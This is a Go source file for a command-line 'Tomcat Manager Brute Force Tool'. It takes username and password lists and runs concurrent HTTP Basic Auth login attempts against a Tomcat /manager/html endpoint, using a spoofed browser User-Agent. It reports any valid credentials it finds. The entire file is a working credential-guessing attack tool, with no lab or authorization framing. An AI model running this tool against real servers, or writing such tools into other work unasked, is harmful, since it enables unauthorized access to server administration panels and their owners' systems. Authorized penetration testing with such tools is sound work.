package main

import (
	"bufio"
	"flag"
	"fmt"
	"net/http"
	"os"
	"strings"
	"sync"
	"time"
)

const (
	defaultThreads = 10
	defaultTimeout = 10
)

type Config struct {
	Target        string
	UserFile      string
	PassFile      string
	SingleUser    string
	SinglePass    string
	Threads       int
	Timeout       int
	Verbose       bool
	StopOnSuccess bool
}

type Result struct {
	Username string
	Password string
	Success  bool
}

func main() {
	config := parseFlags()

	fmt.Println("[*] Tomcat Manager Brute Force Tool")
	fmt.Printf("[*] Target: %s\n", config.Target)
	fmt.Printf("[*] Threads: %d\n", config.Threads)
	fmt.Println()

	users, err := loadCredentials(config.UserFile, config.SingleUser)
	if err != nil {
		fmt.Printf("[!] Error loading usernames: %v\n", err)
		os.Exit(1)
	}

	passwords, err := loadCredentials(config.PassFile, config.SinglePass)
	if err != nil {
		fmt.Printf("[!] Error loading passwords: %v\n", err)
		os.Exit(1)
	}

	fmt.Printf("[*] Loaded %d username(s) and %d password(s)\n", len(users), len(passwords))
	fmt.Println("[*] Starting brute force attack...")
	fmt.Println()

	startTime := time.Now()
	results := bruteForce(config, users, passwords)
	elapsed := time.Since(startTime)

	fmt.Println()
	fmt.Println("[*] Attack completed!")
	fmt.Printf("[*] Time elapsed: %s\n", elapsed)
	fmt.Printf("[*] Total attempts: %d\n", len(users)*len(passwords))
	fmt.Println()

	if len(results) > 0 {
		fmt.Println("[+] Valid credentials found:")
		for _, result := range results {
			fmt.Printf("[+] %s:%s\n", result.Username, result.Password)
		}
	} else {
		fmt.Println("[-] No valid credentials found")
	}
}

func parseFlags() *Config {
	config := &Config{}

	flag.StringVar(&config.Target, "target", "", "Target URL (e.g., http://target.com:8080/manager/html)")
	flag.StringVar(&config.UserFile, "userfile", "", "File containing usernames (one per line)")
	flag.StringVar(&config.PassFile, "passfile", "", "File containing passwords (one per line)")
	flag.StringVar(&config.SingleUser, "user", "", "Single username to test")
	flag.StringVar(&config.SinglePass, "pass", "", "Single password to test")
	flag.IntVar(&config.Threads, "threads", defaultThreads, "Number of concurrent threads")
	flag.IntVar(&config.Timeout, "timeout", defaultTimeout, "HTTP timeout in seconds")
	flag.BoolVar(&config.Verbose, "verbose", false, "Verbose output (show failed attempts)")
	flag.BoolVar(&config.StopOnSuccess, "stop", false, "Stop on first valid credential")

	flag.Parse()

	if config.Target == "" {
		fmt.Println("[!] Error: target is required")
		flag.Usage()
		os.Exit(1)
	}

	// Ensure target ends with proper path
	if !strings.Contains(config.Target, "/manager") {
		config.Target = strings.TrimSuffix(config.Target, "/") + "/manager/html"
	}

	if config.UserFile == "" && config.SingleUser == "" {
		fmt.Println("[!] Error: either -userfile or -user is required")
		flag.Usage()
		os.Exit(1)
	}

	if config.PassFile == "" && config.SinglePass == "" {
		fmt.Println("[!] Error: either -passfile or -pass is required")
		flag.Usage()
		os.Exit(1)
	}

	return config
}

func loadCredentials(filename, single string) ([]string, error) {
	if single != "" {
		return []string{single}, nil
	}

	file, err := os.Open(filename)
	if err != nil {
		return nil, err
	}
	defer file.Close()

	var credentials []string
	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line != "" && !strings.HasPrefix(line, "#") {
			credentials = append(credentials, line)
		}
	}

	if err := scanner.Err(); err != nil {
		return nil, err
	}

	return credentials, nil
}

func bruteForce(config *Config, users, passwords []string) []Result {
	var (
		wg           sync.WaitGroup
		mu           sync.Mutex
		validCreds   []Result
		stopFlag     bool
		attemptCount int
	)

	jobs := make(chan [2]string, len(users)*len(passwords))
	semaphore := make(chan struct{}, config.Threads)

	// Generate all combinations
	for _, user := range users {
		for _, pass := range passwords {
			jobs <- [2]string{user, pass}
		}
	}
	close(jobs)

	client := &http.Client{
		Timeout: time.Duration(config.Timeout) * time.Second,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	for job := range jobs {
		if config.StopOnSuccess && stopFlag {
			break
		}

		wg.Add(1)
		semaphore <- struct{}{}

		go func(user, pass string) {
			defer wg.Done()
			defer func() { <-semaphore }()

			if config.StopOnSuccess && stopFlag {
				return
			}

			success, err := attemptLogin(client, config.Target, user, pass)

			mu.Lock()
			attemptCount++
			if err == nil {
				if success {
					fmt.Printf("[+] SUCCESS: %s:%s\n", user, pass)
					validCreds = append(validCreds, Result{
						Username: user,
						Password: pass,
						Success:  true,
					})
					if config.StopOnSuccess {
						stopFlag = true
					}
				} else if config.Verbose {
					fmt.Printf("[-] Failed: %s:%s\n", user, pass)
				}
			} else if config.Verbose {
				fmt.Printf("[!] Error testing %s:%s - %v\n", user, pass, err)
			}

			// Progress indicator every 10 attempts
			if attemptCount%10 == 0 && !config.Verbose {
				fmt.Printf("\r[*] Attempts: %d", attemptCount)
			}
			mu.Unlock()

			// Small delay to avoid overwhelming the server
			time.Sleep(100 * time.Millisecond)
		}(job[0], job[1])
	}

	wg.Wait()

	return validCreds
}

func attemptLogin(client *http.Client, target, username, password string) (bool, error) {
	req, err := http.NewRequest("GET", target, nil)
	if err != nil {
		return false, err
	}

	req.SetBasicAuth(username, password)
	req.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36")

	resp, err := client.Do(req)
	if err != nil {
		return false, err
	}
	defer resp.Body.Close()

	// Tomcat returns 401 for invalid credentials
	// 200 or 30x for valid credentials
	if resp.StatusCode == http.StatusOK ||
		resp.StatusCode == http.StatusFound ||
		resp.StatusCode == http.StatusMovedPermanently {
		return true, nil
	}

	return false, nil
}
